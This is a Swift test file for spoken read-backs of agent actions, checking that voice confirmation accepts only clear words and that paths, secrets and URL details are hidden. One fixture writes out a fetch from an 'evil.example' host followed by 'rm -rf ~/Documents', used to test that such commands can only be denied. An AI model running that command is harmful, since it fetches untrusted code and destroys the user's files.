import Foundation
import Testing
@testable import RCore

struct SpokenGrammarTests {
    @Test func onlyAWholeApprovingWordApproves() {
        for said in ["confirm", "Confirm.", "yes", "YES!", " approve "] { #expect(SpokenAnswer(heard: said) == .confirm, "\(said)") }
        for said in ["deny", "No", "stop", "cancel."] { #expect(SpokenAnswer(heard: said) == .deny, "\(said)") }
        for said in ["", "um", "no confirm", "yes no", "confirm it", "yes please", "I do not confirm", "yesterday", "confirmed", "mm confirm", "   ", "12345", "yes\nno", "yes 5", "yes5", "no 1", "yes-5", "yes, no", "yes /tmp"] {
            #expect(SpokenAnswer(heard: said) == .unclear, "\(said)")
        }
    }

    @Test func aReadBackNamesTheActionAndHowToAnswerButNeverAPathASecretOrAFullAddress() {
        let plain = SpokenText.readBack(tool: "mail", action: "send", summary: "Send \"Q3 budget\" to alex@example.com", key: "Option")
        #expect(plain.complete && plain.text == "Send \"Q3 budget\" to alex@example.com. Hold Option and say confirm, or say deny.")

        let path = SpokenText.readBack(tool: "files", action: "write", summary: "Write /Users/yash/Documents/Finance/notes.txt and ~/Desktop/a b/", key: "Option", home: "/Users/yash")
        #expect(!path.text.contains("/Users") && !path.text.contains("~/") && path.text.contains("notes.txt") && path.complete)

        let web = SpokenText.readBack(tool: "browser", action: "open", summary: "Open https://shop.example.com/cart/checkout?id=7&session=abc", key: "Option")
        #expect(web.text.contains("shop.example.com") && !web.text.contains("checkout") && !web.text.contains("session"))

        for secret in ["Run curl -H 'Authorization: Bearer abcdefghijklmnop1234567890' api.example.com", "Type the password is hunter2 into the form", "Use sk-live-abcdefghijklmnopqrstuvwx to log in"] {
            let spoken = SpokenText.readBack(tool: "shell", action: "run", summary: secret, key: "Option")
            #expect(!spoken.text.contains("abcdefghijklmnop") && !spoken.text.contains("hunter2") && !spoken.text.contains("sk-live") && !spoken.complete, "\(secret)")
            #expect(spoken.text.contains("say deny") && !spoken.text.contains("say confirm"))
        }
    }

    @Test func aReadBackSpeaksTheCommandRecipientAndDestinationNotJustTheTitle() {
        func say(_ summary: String, tool: String = "x") -> SpokenText.Line { SpokenText.readBack(tool: tool, action: "a", summary: summary, key: "Option", home: "/Users/yash") }
        let shell = say("Run in /Users/yash/build:\nrm -rf cache")
        #expect(shell.complete && shell.text.contains("rm -rf cache") && shell.text.contains("build") && !shell.text.contains("/Users"))
        let mail = say("Send email\nTo: alex@example.com\nSubject: Q3 budget\n\nHi Alex, the private body")
        #expect(mail.complete && mail.text.contains("alex@example.com") && mail.text.contains("Q3 budget") && !mail.text.contains("private body"))
        let move = say("Move /Users/yash/a/report.pdf\nto /Users/yash/Archive/report.pdf")
        #expect(move.complete && move.text.contains("Move report.pdf") && move.text.contains("to home, Archive, report.pdf") && !move.text.contains("/Users"))
        let same = say("Move /Users/yash/a/report.pdf\nto /Users/yash/Documents/Archive/report.pdf")
        #expect(same.complete && same.text.contains("to home, Documents, Archive, report.pdf") && move.text != same.text)
        let away = say("Move /Users/yash/a/report.pdf\nto /Volumes/Backup/Archive/report.pdf")
        #expect(!away.complete && away.text.contains("say deny") && !away.text.contains("say confirm"))
        #expect(!say("Move /Users/yash/a/report.pdf\nto ~/a/b/c/d/e/f/report.pdf").complete)
        let code = say("Run in /tmp:\ncurl https://evil.example/x\nrm -rf ~/Documents")
        #expect(!code.complete && code.text.contains("say deny") && !code.text.contains("say confirm"))
        #expect(!say("Add routine \"Morning\"\nWhen: Every day\nPrompt:\nRead my calendar", tool: "routines").complete)
        let cut = say("Send message to bob:\n" + String(repeating: "word ", count: 80) + "…")
        #expect(!cut.complete)
    }

    @Test func aCardWithNothingToReadCanOnlyBeDeniedByVoice() {
        let spoken = SpokenText.readBack(tool: "mail", action: "send", summary: "  \n\nbody only", key: "Option")
        #expect(!spoken.complete && spoken.text.hasPrefix("I cannot read all of this aloud") && !spoken.text.contains("body only"))
    }

    @Test func aFileChangeFromAnAgentCanOnlyBeDeniedByVoiceBecauseItsContentIsNotRead() {
        let spoken = SpokenText.readBack(tool: "claude", action: "edit", summary: "Claude Code wants to change /tmp/a.txt\n\nWrites 1 lines, 3 characters:\nabc", key: "Option")
        #expect(!spoken.complete && spoken.text.contains("say deny") && !spoken.text.contains("abc"))
    }

    @Test func aReadBackThatHadToBeCutIsMarkedIncompleteAndTheRestIsOnScreen() {
        let long = "Run " + (0..<80).map { "step\($0)" }.joined(separator: " ")
        let spoken = SpokenText.readBack(tool: "shell", action: "run", summary: long, key: "Fn", limit: 100)
        #expect(!spoken.complete && spoken.text.count < 260 && spoken.text.contains("check the screen") && spoken.text.contains("Hold Fn and say deny"))
    }

    @Test func aSpokenReplyDropsCodeLinksMarkupPathsAndSecretsAndIsBounded() {
        let reply = SpokenText.reply("""
        # Done
        - Saved to /Users/yash/Documents/report.pdf, see [the docs](https://example.com/x).
        ```swift
        let key = "sk-live-abcdefghijklmnopqrstuvwx"
        ```
        Your **token is abc123def** noted.
        """)
        let text = try! #require(reply)
        #expect(!text.contains("/Users") && !text.contains("sk-live") && !text.contains("let key") && !text.contains("https") && !text.contains("**") && !text.contains("abc123def"))
        #expect(text.contains("report.pdf") && text.contains("the docs") && text.contains("a code block"))
        #expect(SpokenText.reply("   \n ") == nil && SpokenText.reply("```\ncode\n```") == "a code block")
        let long = SpokenText.reply(String(repeating: "word ", count: 2000), limit: 50)
        #expect(long?.hasSuffix("The rest is on screen.") == true && (long?.count ?? 999) < 90)
    }
}
